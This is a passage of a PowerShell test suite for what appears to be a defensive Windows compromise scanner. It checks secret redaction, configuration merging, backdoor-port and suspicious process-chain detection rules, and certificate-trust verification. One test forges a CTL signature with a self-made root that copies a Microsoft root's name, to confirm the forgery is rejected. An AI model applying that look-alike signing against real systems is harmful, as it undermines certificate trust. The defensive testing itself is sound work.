    $shapeOk = ($redShape.One -is [array] -and $redShape.One.Count -eq 1 -and $redShape.One[0] -eq "REDACTED-USER" -and
                $redShape.Port -is [array] -and $redShape.Port[0] -eq 445 -and $redShape.Empty -is [array] -and $redShape.Empty.Count -eq 0 -and
                $redShape.Nested.Count -eq 2 -and $redShape.Nested[0] -is [array] -and $redShape.Nested[0].Count -eq 2 -and
                $redShape.Obj.L -is [array] -and $redShape.Obj.L.Count -eq 1)
    Assert-True $shapeOk "Invoke-RedactObject keeps one-element, empty and nested arrays as arrays" ($redShape | ConvertTo-Json -Depth 4 -Compress)
    $script:RedactMode = $false
    $script:RedactMap = @{}

    Write-TestHeader "Command Line Secrets"
    $cmdCases = @(
        @('app.exe --password hunter2 --port 80', 'app.exe --password **** --port 80'),
        @('tool.exe -token:abc123 -v', 'tool.exe -token:**** -v'),
        @('svc.exe /pwd="s3cret value" /x', 'svc.exe /pwd=**** /x'),
        @('sqlcmd "Server=db;User Id=sa;Password=P@ss;"', 'sqlcmd "Server=db;User Id=sa;Password=****;"'),
        @('curl -H "Authorization: Bearer eyJhbGci.x-y_z" https://api', 'curl -H "Authorization: Bearer ****" https://api'),
        @('git clone https://user:ghp_abc@github.com/o/r', 'git clone https://user:****@github.com/o/r'),
        @('notepad.exe C:\notes\passwords.txt', 'notepad.exe C:\notes\passwords.txt')
    )
    $cmdWrong = @($cmdCases | Where-Object { (Protect-CommandLine $_[0]) -ne $_[1] } | ForEach-Object { "$(Protect-CommandLine $_[0])" })
    Assert-True ($cmdWrong.Count -eq 0) "Protect-CommandLine masks password/token options, key=value secrets, Bearer tokens and URL credentials, and nothing else" ($cmdWrong -join " | ")

    Write-TestHeader "Config Defaults"
    function ConvertTo-NormalizedValue {
        param($Value)
        if ($null -eq $Value) { return "" }
        if ($Value -is [string] -or $Value -is [ValueType]) { return "$Value" }
        if ($Value -is [System.Collections.IDictionary]) {
            return "{" + (($Value.Keys | Sort-Object | ForEach-Object { "$_=$(ConvertTo-NormalizedValue $Value[$_])" }) -join ";") + "}"
        }
        if ($Value -is [System.Collections.IEnumerable]) {
            return "[" + ((@($Value) | ForEach-Object { ConvertTo-NormalizedValue $_ }) -join "|") + "]"
        }
        return "{" + (($Value.PSObject.Properties | Sort-Object Name | ForEach-Object { "$($_.Name)=$(ConvertTo-NormalizedValue $_.Value)" }) -join ";") + "}"
    }
    $defaultCfg = Get-DefaultConfig
    $exampleCfg = Get-Content "$repoRoot\config\config.example.json" -Raw | ConvertFrom-Json
    $defaultKeys = @($defaultCfg.PSObject.Properties.Name | Sort-Object)
    $exampleKeys = @($exampleCfg.PSObject.Properties.Name | Sort-Object)
    $keyDiff = @(Compare-Object $defaultKeys $exampleKeys | ForEach-Object { "$($_.InputObject)$($_.SideIndicator)" })
    Assert-True ($keyDiff.Count -eq 0) "config.example.json has the same keys as Get-DefaultConfig" ($keyDiff -join ", ")
    # Copying the example (as the README says) must not change behaviour: every value matches the defaults
    $valueDiff = @($defaultKeys | Where-Object { $_ -in $exampleKeys -and
        (ConvertTo-NormalizedValue $defaultCfg.$_) -ne (ConvertTo-NormalizedValue $exampleCfg.$_) })
    Assert-True ($valueDiff.Count -eq 0) "config.example.json values match Get-DefaultConfig" ($valueDiff -join ", ")
    Assert-True (@($exampleCfg.Suppressions).Count -eq 0 -and @($exampleCfg.TrustedAppDirs).Count -eq 0) "config.example.json suppresses nothing and trusts no extra app folders"
    $oldUserCfg = [PSCustomObject]@{ TrustedIPs = @("10.9.9.9"); AccountMaxAgeDays = 14 }
    $mergedCfg = Merge-Config -Defaults $defaultCfg -UserConfig $oldUserCfg
    Assert-True ($mergedCfg.AccountMaxAgeDays -eq 14 -and @($mergedCfg.TrustedIPs).Count -eq 1 -and @($mergedCfg.BackdoorPorts).Count -gt 0 -and $mergedCfg.MaxVTLookups -eq $defaultCfg.MaxVTLookups) "Older config files get defaults for keys they lack"
    $ruleCfg = '{ "SuspiciousParentChild": [{ "Parent": "teams.exe", "Child": "cmd.exe" }], "SuspiciousTempExtensions": [".jar", ".EXE"], "RemoveDefaults": { "SuspiciousTempExtensions": [".ps1"], "BackdoorPorts": [4444] }, "TrustedPorts": [1] }' | ConvertFrom-Json
    $ruleMerged = Merge-Config -Defaults $defaultCfg -UserConfig $ruleCfg
    $chainIds = @($ruleMerged.SuspiciousParentChild | ForEach-Object { Get-ConfigItemId $_ })
    $mergeOk = (@($ruleMerged.SuspiciousParentChild).Count -eq @($defaultCfg.SuspiciousParentChild).Count + 1 -and $chainIds -contains "teams.exe|cmd.exe" -and
                @($ruleMerged.SuspiciousTempExtensions) -contains ".jar" -and @($ruleMerged.SuspiciousTempExtensions) -notcontains ".ps1" -and
                @($ruleMerged.SuspiciousTempExtensions | Where-Object { $_ -eq ".exe" }).Count -eq 1 -and
                @($ruleMerged.BackdoorPorts) -notcontains 4444 -and @($ruleMerged.BackdoorPorts).Count -eq @($defaultCfg.BackdoorPorts).Count - 1 -and
                @($ruleMerged.TrustedPorts).Count -eq 1)
    Assert-True $mergeOk "Detection-rule lists extend the built-ins, RemoveDefaults drops built-ins, trust lists are replaced" "chains=$(@($ruleMerged.SuspiciousParentChild).Count) ext=$(@($ruleMerged.SuspiciousTempExtensions) -join ',') ports=$(@($ruleMerged.BackdoorPorts) -join ',')"
    $badCfg = Merge-Config -Defaults (Get-DefaultConfig) -UserConfig ('{ "TrustedCompany": ["x"], "AccountMaxAgeDays": "seven", "MaxVTLookups": "4", "TrustedPorts": 8080, "Suppressions": [{ "key": "x" }], "maxvtlookups2": 1 }' | ConvertFrom-Json)
    $badProblems = @(Test-Config -Config $badCfg -Defaults (Get-DefaultConfig))
    $cfgOk = ($badProblems.Count -eq 5 -and ($badProblems -join "|") -match "Unknown key 'TrustedCompany'.*did you mean 'TrustedCompanies'" -and
              $badCfg.AccountMaxAgeDays -eq (Get-DefaultConfig).AccountMaxAgeDays -and $badCfg.MaxVTLookups -eq 4 -and
              @($badCfg.TrustedPorts).Count -eq @((Get-DefaultConfig).TrustedPorts).Count -and -not $badCfg.PSObject.Properties["TrustedCompany"])
    Assert-True $cfgOk "Test-Config reports unknown keys, wrong types and never-matching suppressions, and falls back to defaults" ($badProblems -join " | ")
    Assert-True (@(Test-Config -Config (Get-DefaultConfig) -Defaults (Get-DefaultConfig)).Count -eq 0) "The built-in defaults pass Test-Config"
    $fallbackLines = @(Get-ChildItem "$repoRoot\modules" -Filter "Check-*.ps1" | Select-String -Pattern 'if \(\$script:Config\.\w+\) \{[^}]*\} else \{')
    Assert-True ($fallbackLines.Count -eq 0) "No module contains literal fallback values for config keys" (($fallbackLines | ForEach-Object { "$($_.Filename):$($_.LineNumber)" }) -join ", ")

    Write-TestHeader "Outbound Port Classification"
    $script:Config = Get-DefaultConfig
    Assert-True (-not (Test-IsUncommonRemotePort 443) -and -not (Test-IsUncommonRemotePort 80) -and -not (Test-IsUncommonRemotePort 53)) "Outbound 443/80/53 are not uncommon ports"
    Assert-True (Test-IsUncommonRemotePort 23) "Outbound port 23 is an uncommon port"
    $script:Config = @{}

    Write-TestHeader "Event Log Clear Parsing"
    $xml104 = '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>104</EventID></System><UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog"><SubjectUserName>alice</SubjectUserName><SubjectDomainName>CONTOSO</SubjectDomainName><Channel>System</Channel><BackupPath></BackupPath></LogFileCleared></UserData></Event>'
    $info104 = ConvertFrom-LogClearedXml $xml104
    Assert-True ($info104.Channel -eq "System" -and $info104.Account -eq "CONTOSO\alice") "Event 104 channel and account are read by name" "Channel=$($info104.Channel) Account=$($info104.Account)"
    $clearSources = @(Get-ChildItem "$repoRoot\modules" -Filter "Check-*.ps1" | Select-String -Pattern "EventID=1102\]|Id\s*=\s*1102" | Select-Object -ExpandProperty Path -Unique)
    Assert-True ($clearSources.Count -eq 1) "Event log clears (1102) are detected by exactly one module" "$($clearSources.Count) modules"

    Write-TestHeader "Root CA Trust List"
    Assert-True ((Get-CertDisplayName 'CN="Electronic Arts, Inc.", OU=EA, O="Electronic Arts, Inc."') -eq 'Electronic Arts, Inc.') "Root CA display name has no surrounding quotes"
    $trustedRoots = Get-TrustedRootThumbprints
    $selfSigned = [System.Security.Cryptography.X509Certificates.CertificateRequest]::new("CN=AmIHacked Test Root", [System.Security.Cryptography.RSA]::Create(2048), [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1).CreateSelfSigned([DateTimeOffset]::Now, [DateTimeOffset]::Now.AddDays(1))
    Assert-True (-not $trustedRoots.Thumbprints.ContainsKey($selfSigned.Thumbprint)) "A new self-signed root is not on the trusted root list"
    Assert-True ($null -ne $trustedRoots.PSObject.Properties["PolicyThumbprints"] -and @($trustedRoots.Thumbprints.Values | Where-Object { $_ -eq "Enterprise" }).Count -eq 0) "Roots deployed by policy are listed separately and are not on the trusted root list"
    if ($trustedRoots.FromCtl) {
        # Microsoft Root Certificate Authority 2011, present in every Windows 10/11 Root store
        Assert-True ($trustedRoots.Thumbprints.ContainsKey("8F43288AD272F3103B6FB1428485EA3014C0BCFE")) "Windows default root is on the trusted root list (authroot CTL)"
    }

    Write-TestHeader "Authroot CTL Verification"
    Assert-True (-not (Test-AuthRootCtl ([byte[]](1..64))).Valid) "Bytes that are not a signed CMS message are not accepted as the authroot CTL"
    $realCtl = $null
    try { $realCtl = [byte[]](Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\SystemCertificates\AuthRoot\AutoUpdate' -ErrorAction Stop).EncodedCtl } catch { Write-Verbose "No cached authroot CTL: $_" }
    if ($realCtl) {
        $ctlCheck = Test-AuthRootCtl $realCtl
        Assert-True ($ctlCheck.Valid -and $ctlCheck.Thumbprints.Count -gt 100 -and $ctlCheck.Thumbprints -contains "8F43288AD272F3103B6FB1428485EA3014C0BCFE") "The cached authroot CTL verifies against a Microsoft root and its roots are read from the list structure" "valid=$($ctlCheck.Valid) roots=$($ctlCheck.Thumbprints.Count) problem=$($ctlCheck.Problem)"
        # One changed byte in the signed list
        $tamperedCtl = [byte[]]$realCtl.Clone()
        $mid = [int]($tamperedCtl.Length / 2)
        $tamperedCtl[$mid] = $tamperedCtl[$mid] -bxor 0xFF
        $tamperedCheck = Test-AuthRootCtl $tamperedCtl
        Assert-True (-not $tamperedCheck.Valid -and @($tamperedCheck.Thumbprints).Count -eq 0 -and $tamperedCheck.Problem) "An edited authroot CTL is rejected and none of its entries are returned" "valid=$($tamperedCheck.Valid) problem=$($tamperedCheck.Problem)"
        # The same list, re-signed by a self-made root that copies a Microsoft root's name
        Add-Type -AssemblyName System.Security
        $realCms = New-Object System.Security.Cryptography.Pkcs.SignedCms
        $realCms.Decode($realCtl)
        $fakeRoot = [System.Security.Cryptography.X509Certificates.CertificateRequest]::new("CN=Microsoft Root Certificate Authority 2010, O=Microsoft Corporation", [System.Security.Cryptography.RSA]::Create(2048), [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1).CreateSelfSigned([DateTimeOffset]::Now.AddDays(-1), [DateTimeOffset]::Now.AddDays(1))
        $fakeCms = New-Object System.Security.Cryptography.Pkcs.SignedCms ((New-Object System.Security.Cryptography.Pkcs.ContentInfo ((New-Object System.Security.Cryptography.Oid "1.3.6.1.4.1.311.10.1"), $realCms.ContentInfo.Content)), $false)
        $fakeCms.ComputeSignature((New-Object System.Security.Cryptography.Pkcs.CmsSigner $fakeRoot))
        $fakeCheck = Test-AuthRootCtl $fakeCms.Encode()
        Assert-True (-not $fakeCheck.Valid -and $fakeCheck.Problem -match "does not chain to a Microsoft root") "A CTL signed by a look-alike root is rejected" "valid=$($fakeCheck.Valid) problem=$($fakeCheck.Problem)"

        # Registry read mocked to return the edited list: its entries are not trusted, and the problem is reported
        $authRootStore = New-Object System.Security.Cryptography.X509Certificates.X509Store("AuthRoot", "LocalMachine")
        $authRootStore.Open("ReadOnly")
        $storeThumbprints = @($authRootStore.Certificates | ForEach-Object Thumbprint)
        $authRootStore.Close()
        $ctlOnly = @($ctlCheck.Thumbprints | Where-Object { $_ -notin $storeThumbprints }) | Select-Object -First 1
        function Get-ItemProperty {
            [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path, [Parameter(Position = 1)][string[]]$Name)
            if ("$Path" -like "*AuthRoot\AutoUpdate*") { return [PSCustomObject]@{ EncodedCtl = $tamperedCtl } }
            Microsoft.PowerShell.Management\Get-ItemProperty @PSBoundParameters
        }
        try { $tamperedRoots = Get-TrustedRootThumbprints } finally { Remove-Item Function:\Get-ItemProperty }
        Assert-True (-not $tamperedRoots.FromCtl -and $tamperedRoots.CtlProblem -and (-not $ctlOnly -or -not $tamperedRoots.Thumbprints.ContainsKey($ctlOnly))) "With an edited cached CTL, its roots are not trusted and the problem is returned" "FromCtl=$($tamperedRoots.FromCtl) problem=$($tamperedRoots.CtlProblem)"
    } else {
        Write-Host "  [SKIP] No cached authroot CTL on this machine" -ForegroundColor Yellow
    }

    # The module raises the CRITICAL finding when the CTL does not verify
    . "$repoRoot\modules\Check-DefenseEvasion.ps1"
    function Get-TrustedRootThumbprints { [PSCustomObject]@{ Thumbprints = @{}; PolicyThumbprints = @{}; FromCtl = $false; CtlProblem = "its signature does not verify (mock)" } }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Invoke-DefenseEvasionChecks *> $null } finally { Remove-Item Function:\Get-TrustedRootThumbprints; . "$repoRoot\modules\Check-DefenseEvasion.ps1" }
    $ctlHits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-DE-AUTHROOT-CTL-INVALID" })
    Assert-True ($ctlHits.Count -eq 1 -and $ctlHits[0].Severity -eq "CRITICAL" -and $ctlHits[0].Description -match "mock") "A cached CTL that fails verification is reported as CRITICAL" "$($ctlHits.Count) findings"

    Write-TestHeader "Proxy Configuration"
    Assert-True ((Get-PacUrlSeverity "http://wpad.corp.example.com/proxy.pac") -eq "WARNING" -and (Get-PacUrlSeverity "http://wpad.corp.example.com/proxy.pac" $true) -eq "INFO") "PAC URL on a host name is WARNING (INFO when set by policy)"
    Assert-True ((Get-PacUrlSeverity "file:///C:/Users/a/AppData/x.pac") -eq "CRITICAL" -and (Get-PacUrlSeverity "http://203.0.113.9/p.pac" $true) -eq "CRITICAL") "PAC URL from a local file or raw IP is CRITICAL"
    $directBlob = [byte[]](0x18,0,0,0, 0,0,0,0, 1,0,0,0, 0,0,0,0, 0,0,0,0)
    $proxyText = [System.Text.Encoding]::ASCII.GetBytes("10.0.0.5:8080"); $bypassText = [System.Text.Encoding]::ASCII.GetBytes("<local>")
    $proxyBlob = [byte[]](@(0x18,0,0,0, 0,0,0,0, 3,0,0,0) + [BitConverter]::GetBytes([int]$proxyText.Length) + $proxyText + [BitConverter]::GetBytes([int]$bypassText.Length) + $bypassText)
    $decodedProxy = ConvertFrom-WinHttpSettings $proxyBlob
    Assert-True (-not (ConvertFrom-WinHttpSettings $directBlob).UsesProxy -and $decodedProxy.UsesProxy -and $decodedProxy.Proxy -eq "10.0.0.5:8080" -and $decodedProxy.Bypass -eq "<local>") "WinHTTP proxy settings decode (direct vs named proxy)"

    Write-TestHeader "PowerShell Profile Candidates"
    $fakeUsers = Join-Path $testTempDir "Users"
    New-Item -ItemType Directory -Path (Join-Path $fakeUsers "bob\Documents\PowerShell") -Force | Out-Null
    New-Item -ItemType Directory -Path (Join-Path $fakeUsers "Public") -Force | Out-Null
    $candidates = @(Get-PowerShellProfileCandidates -AllUsers -UsersRoot $fakeUsers -CurrentUserDocuments (Join-Path $testTempDir "MyDocs") -CurrentUserName "me")
    $candidatePaths = @($candidates | ForEach-Object { $_.Path })
    Assert-True ($candidatePaths -contains (Join-Path $testTempDir "MyDocs\PowerShell\Microsoft.PowerShell_profile.ps1") -and
                 $candidatePaths -contains (Join-Path $testTempDir "MyDocs\WindowsPowerShell\Microsoft.PowerShell_profile.ps1") -and
                 $candidatePaths -contains (Join-Path $env:ProgramFiles "PowerShell\7\profile.ps1")) "Profile scan covers both PowerShell editions regardless of host"
    # Suffix match: TEMP can be an 8.3 short path (C:\Users\RUNNER~1\...) while Get-ChildItem returns long names
    Assert-True (@($candidatePaths | Where-Object { $_ -like "*\bob\Documents\PowerShell\profile.ps1" }).Count -gt 0 -and
                 @($candidates | Where-Object { $_.Owner -eq "bob" }).Count -gt 0 -and
                 @($candidates | Where-Object { $_.Owner -eq "Public" }).Count -eq 0) "Profile scan covers other users (as admin) and records the owner"
    $selfOnly = @(Get-PowerShellProfileCandidates -UsersRoot $fakeUsers -CurrentUserDocuments (Join-Path $testTempDir "MyDocs") -CurrentUserName "me")
    Assert-True (@($selfOnly | Where-Object { $_.Owner -eq "bob" }).Count -eq 0) "Without admin, other users' profiles are not scanned"

    Write-TestHeader "VirusTotal Lookup Limits"
    $vtFiles = foreach ($i in 1..6) { $vf = Join-Path $testTempDir "vt$i.bin"; "vt sample $i" | Set-Content $vf; Get-Item $vf }
    function Invoke-RestMethod { [CmdletBinding()] param($Uri, $Headers, $Method, $Body, [int]$TimeoutSec) $script:VTCalls++; $script:VTTimeout = $TimeoutSec; throw "mock HTTP error" }
    function Get-HttpStatusCode { param($ErrorRecord) $script:MockHttpStatus }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:VTCalls = 0; $script:MockHttpStatus = 404
    Invoke-VirusTotalLookups -Files $vtFiles -ApiKey "x" -MaxLookups 4 *> $null
    Assert-True ($script:VTCalls -eq 4 -and @($script:Findings | Where-Object { $_.Title -like "Unknown to VirusTotal*" }).Count -eq 4) "404 responses count toward MaxVTLookups" "$($script:VTCalls) requests"
    foreach ($code in @(401, 429)) {
        $script:VTCalls = 0; $script:MockHttpStatus = $code
        $vtOut = Invoke-VirusTotalLookups -Files $vtFiles -ApiKey "x" -MaxLookups 4 *>&1 | Out-String
        Assert-True ($script:VTCalls -eq 1 -and $vtOut -match "HTTP $code") "HTTP $code stops VirusTotal lookups with a visible status line" "$($script:VTCalls) requests"
    }
    Assert-True ($script:VTTimeout -gt 0 -and $script:VTTimeout -le 30) "VirusTotal requests set a short timeout" "TimeoutSec=$($script:VTTimeout)"
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:VTCalls = 0; $script:MockHttpStatus = $null
    Invoke-VirusTotalLookups -Files $vtFiles -ApiKey "x" -MaxLookups 4 *> $null
    $vtFail = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-VT-LOOKUP-FAILED" })
    Assert-True ($vtFail.Count -eq 1 -and $vtFail[0].Details.Failed -eq 4) "Failed VirusTotal lookups are recorded as one INFO finding" "$($vtFail.Count) findings"
    Remove-Item Function:\Invoke-RestMethod, Function:\Get-HttpStatusCode
    . "$repoRoot\lib\Helpers.ps1"

    Write-TestHeader "Unquoted Service Paths"
    Assert-True ((Test-UnquotedServicePath 'C:\Program Files\Vendor\svc.exe') -and
                 -not (Test-UnquotedServicePath 'C:\Tools\svc.exe --run now') -and
                 -not (Test-UnquotedServicePath '"C:\Program Files\Vendor\svc.exe" -x') -and
                 -not (Test-UnquotedServicePath 'C:\Windows\System32\svchost.exe -k Local Service')) "Unquoted service path check only looks at the executable part"

    Write-TestHeader "Module Selection"
    $avail = @(Get-ScanModules -ModulesDir "$repoRoot\modules" | ForEach-Object { $_.Name })
    Assert-True ($avail -contains "Network" -and $avail -contains "FileSystem") "Modules are discovered from modules\Check-*.ps1"
    $sel = Resolve-ModuleSelection -Available $avail -Modules @("network") -SkipModules @()
    Assert-True ($sel.Skip -notcontains "Network" -and $sel.Skip -contains "Processes" -and $sel.Skip -notcontains "Baseline" -and $sel.Unknown.Count -eq 0) "-Modules runs only the named modules (case-insensitive), Baseline kept"
    $sel = Resolve-ModuleSelection -Available $avail -SkipModules @("Netwrok", "Baseline")
    Assert-True ($sel.Unknown -contains "Netwrok" -and $sel.Skip -contains "Baseline" -and $sel.Skip -notcontains "Network") "Unknown -SkipModules names are reported"
    $sel = Resolve-ModuleSelection -Available $avail -SkipModules @("Network, Accounts")
    Assert-True ($sel.Skip -contains "Network" -and $sel.Skip -contains "Accounts" -and $sel.Unknown.Count -eq 0) "A comma-separated single string (powershell.exe -File) is split into names"
    $listOut = & (Get-Process -Id $PID).Path -NoProfile -ExecutionPolicy Bypass -File "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -ListModules 2>&1 | Out-String
    Assert-True ($listOut -match "(?m)^Network\s+Network Indicators" -and $listOut -notmatch "AM I HACKED") "-ListModules prints module names and descriptions without scanning"

    Write-TestHeader "Hosts File Security Entries"
    $adBlock = @("0.0.0.0 googleads.g.doubleclick.net", "0.0.0.0 google-analytics.com", "0.0.0.0 avgthing.example.com", "0.0.0.0 example.com # virustotal", "0.0.0.0 vortex.data.microsoft.com")
    Assert-True (@(Get-HostsSecurityEntry -Lines $adBlock).Count -eq 0) "Ad-block and telemetry hosts lines are not security entries"
    $secHosts = @("0.0.0.0 www.virustotal.com", "1.2.3.4 update.microsoft.com", "127.0.0.1 example.com download.windowsupdate.com")
    Assert-True (@(Get-HostsSecurityEntry -Lines ($secHosts + $adBlock)).Count -eq 3) "Security/update hosts lines are detected"

    Write-TestHeader "Finding Rule IDs"
    # Every Add-Finding call outside the tests passes a constant -RuleId; IDs are unique and match docs/RULES.md
    $ruleCalls = [System.Collections.ArrayList]::new()
    $missingRule = [System.Collections.ArrayList]::new()
    $codeFiles = @(Get-Item "$repoRoot\AmIHacked.ps1") + @(Get-ChildItem "$repoRoot\lib", "$repoRoot\modules" -Filter "*.ps1")
    foreach ($codeFile in $codeFiles) {
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($codeFile.FullName, [ref]$null, [ref]$null)
        $calls = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq "Add-Finding" }, $true)
        foreach ($call in $calls) {
            $els = $call.CommandElements
            $idx = -1
            for ($i = 0; $i -lt $els.Count; $i++) { if ($els[$i] -is [System.Management.Automation.Language.CommandParameterAst] -and $els[$i].ParameterName -eq "RuleId") { $idx = $i } }
            if ($idx -ge 0 -and $idx + 1 -lt $els.Count -and $els[$idx + 1] -is [System.Management.Automation.Language.StringConstantExpressionAst]) {
                $ruleCalls.Add($els[$idx + 1].Value) | Out-Null
            } else {
                $missingRule.Add("$($codeFile.Name):$($call.Extent.StartLineNumber)") | Out-Null
            }
        }
    }
    $dupRules = @($ruleCalls | Group-Object | Where-Object { $_.Count -gt 1 } | ForEach-Object Name)
    $badFormat = @($ruleCalls | Where-Object { $_ -cnotmatch '^AIH-[A-Z]+-[A-Z0-9-]+$' })
    Assert-True ($ruleCalls.Count -ge 90 -and $missingRule.Count -eq 0) "Every Add-Finding call has a constant -RuleId" "$($ruleCalls.Count) with IDs; missing: $($missingRule -join ', ')"
    Assert-True ($dupRules.Count -eq 0 -and $badFormat.Count -eq 0) "Rule IDs are unique and follow AIH-<AREA>-<NAME>" "duplicates: $($dupRules -join ', '); bad: $($badFormat -join ', ')"
    $docRules = @([regex]::Matches((Get-Content "$repoRoot\docs\RULES.md" -Raw), '(?m)^\| `(AIH-[A-Z0-9-]+)`') | ForEach-Object { $_.Groups[1].Value })
    $undocumented = @($ruleCalls | Where-Object { $_ -notin $docRules })
    $staleDocs = @($docRules | Where-Object { $_ -notin $ruleCalls })
    Assert-True ($undocumented.Count -eq 0 -and $staleDocs.Count -eq 0) "docs/RULES.md lists exactly the rule IDs used in the code" "undocumented: $($undocumented -join ', '); not in code: $($staleDocs -join ', ')"

    Write-TestHeader "Response Catalog"
    $evidenceKinds = @("file", "process", "service", "task", "registry", "account", "listener", "none")
    $responseKinds = @("RegistryValue", "FileQuarantine", "HostsEntry", "ScheduledTask", "WmiSubscription", "DefenderExclusion", "Proxy", "Account", "Service", "Guided:EndProcess", "Guided:SystemFileRepair", "Guided:General", "None")
    $catalogKeys = @($script:ResponseRules.Keys)
    $uncataloged = @($docRules | Where-Object { $_ -notin $catalogKeys })
    $staleCatalog = @($catalogKeys | Where-Object { $_ -notin $docRules })
    Assert-True ($uncataloged.Count -eq 0 -and $staleCatalog.Count -eq 0) "The response catalog has exactly the rule IDs in docs/RULES.md" "missing: $($uncataloged -join ', '); not in docs: $($staleCatalog -join ', ')"
    $badValues = @($catalogKeys | Where-Object { $script:ResponseRules[$_].Evidence -cnotin $evidenceKinds -or $script:ResponseRules[$_].Response -cnotin $responseKinds })
    Assert-True ($badValues.Count -eq 0) "Every catalog Evidence and Response value is an allowed kind" "bad: $($badValues -join ', ')"
    $spot = @(
        @("AIH-BASE-NEW-TASK", "task", "ScheduledTask"), @("AIH-FS-GHOST-TASK", "task", "Guided:General"),
        @("AIH-PROC-SUSPICIOUS-CHAIN", "process", "Guided:EndProcess"), @("AIH-GEN-NOT-ADMIN", "none", "None"),
        @("AIH-FS-MODIFIED-SYSTEM-EXE", "file", "Guided:SystemFileRepair"), @("AIH-NET-SYSTEM-PROXY", "registry", "Proxy"),
        @("AIH-FS-DEFENDER-EXCLUSION-PATH", "none", "DefenderExclusion"), @("AIH-BASE-NEW-ACCOUNT", "account", "Account")
    )
    $spotBad = @($spot | Where-Object { $r = Get-ResponseRule -RuleId $_[0]; $r.Evidence -ne $_[1] -or $r.Response -ne $_[2] } | ForEach-Object { $_[0] })
    Assert-True ($spotBad.Count -eq 0) "Spot-checked rules map to the evidence kind and response the design names" "wrong: $($spotBad -join ', ')"
    $custom = Get-ResponseRule -RuleId "CUSTOM-MYMODULE-ODD-THING"
    Assert-True ($custom.Evidence -eq "none" -and $custom.Response -eq "None") "A CUSTOM-* rule ID has no evidence and no response"

    Write-TestHeader "Guided Responses"
    $chainFinding = [PSCustomObject]@{ FindingId = "t5chain01"; RuleId = "AIH-PROC-SUSPICIOUS-CHAIN"; Key = "7312"; Title = "Suspicious chain"; Remediation = "End the process and investigate its parent." }
    $chainResp = Get-FindingResponse -Finding $chainFinding -Target @{ ProcessId = 7312; Path = "C:\Fixture\tool.exe" }
    Assert-True ($chainResp.Kind -eq "guided") "A process finding gets a guided response"
    Assert-True (@($chainResp.Commands) -contains "Stop-Process -Id 7312") "The guided process response offers Stop-Process -Id 7312"
    Assert-True ($chainResp.Impact -eq "normal" -and @($chainResp.Undo).Count -eq 0 -and @($chainResp.Steps).Count -ge 3) "The guided process response has steps, no undo and normal impact"
    $chainNoTarget = Get-FindingResponse -Finding $chainFinding -Target $null
    Assert-True ($chainNoTarget.Kind -eq "guided" -and @($chainNoTarget.Commands).Count -eq 0 -and (@($chainNoTarget.Steps) -contains $chainFinding.Remediation)) "A process finding without a target gets its remediation as steps and no commands"
    $adminFinding = [PSCustomObject]@{ FindingId = "t5admin01"; RuleId = "AIH-GEN-NOT-ADMIN"; Key = ""; Title = "Not admin"; Remediation = "Run as administrator." }
    $adminResp = Get-FindingResponse -Finding $adminFinding -Target $null
    Assert-True ($adminResp.Kind -eq "none" -and @($adminResp.Commands).Count -eq 0) "A rule with no response gets Kind none"
    $sysFinding = [PSCustomObject]@{ FindingId = "t5sys0001"; RuleId = "AIH-FS-MODIFIED-SYSTEM-EXE"; Key = "x"; Title = "Modified"; Remediation = "Repair it." }
    $sysResp = Get-FindingResponse -Finding $sysFinding -Target @{ Path = "C:\Fixture\x.exe" }
    Assert-True ($sysResp.Kind -eq "guided" -and @($sysResp.Commands) -contains "DISM /Online /Cleanup-Image /RestoreHealth" -and @($sysResp.Commands) -contains "sfc /scannow") "System file findings get the DISM and sfc repair commands"
    $genFinding = [PSCustomObject]@{ FindingId = "t5gen0001"; RuleId = "AIH-NET-FIREWALL-DISABLED"; Key = ""; Title = "Firewall"; Remediation = "Turn the firewall on." }
    $genResp = Get-FindingResponse -Finding $genFinding -Target $null
    Assert-True ($genResp.Kind -eq "guided" -and @($genResp.Steps) -contains "Turn the firewall on." -and @($genResp.Commands).Count -eq 0) "A general guided response uses the remediation and has no commands"
    $actionFinding = [PSCustomObject]@{ FindingId = "t5act0001"; RuleId = "AIH-BASE-NEW-TASK"; Key = "k"; Title = "Task"; Remediation = "Disable the task." }
    $actionResp = Get-FindingResponse -Finding $actionFinding -Target @{ TaskName = "Fixture" }
    Assert-True ($actionResp.Kind -eq "guided" -and @($actionResp.Steps) -contains "Disable the task.") "A rule with an action type whose functions do not exist yet falls back to guided"
    $script:RedactMode = $true
    $savedRedactMap = $script:RedactMap
    $script:RedactMap = @{ "fixtureuser" = "[USER]" }
    $redResp = Get-FindingResponse -Finding $chainFinding -Target @{ ProcessId = 7312; Path = "C:\Users\fixtureuser\tool.exe" }
    $script:RedactMode = $false
    $script:RedactMap = $savedRedactMap
    Assert-True (@($redResp.Commands) -contains "Stop-Process -Id 7312") "Commands pass through redaction without losing the process id"
    $literalSource = "C:\Users\O'Brien\" + [string][char]0x00DC + "n" + [string][char]0x00EF + " c" + [string][char]0x00F6 + "d" + [string][char]0x00E9 + "\x.exe"
    $roundTrip = Invoke-Expression (ConvertTo-PSLiteral $literalSource)
    Assert-True ($roundTrip -ceq $literalSource) "ConvertTo-PSLiteral output evaluates back to the original string"

    Write-TestHeader "Light Evidence"
    $evFile = Join-Path $testTempDir "quarterly_report_draft.txt"
    Set-Content -LiteralPath $evFile -Value "quarterly report draft" -Encoding ASCII
    $expectedHash = (Get-FileHash -LiteralPath $evFile -Algorithm SHA256).Hash
    $expectedSize = (Get-Item -LiteralPath $evFile).Length
    function Get-Content { param([string]$LiteralPath, [string]$Stream, $ErrorAction)
        if ($Stream -eq 'Zone.Identifier') { return @('[ZoneTransfer]', 'ZoneId=3', 'HostUrl=https://example.test/report.pdf') }
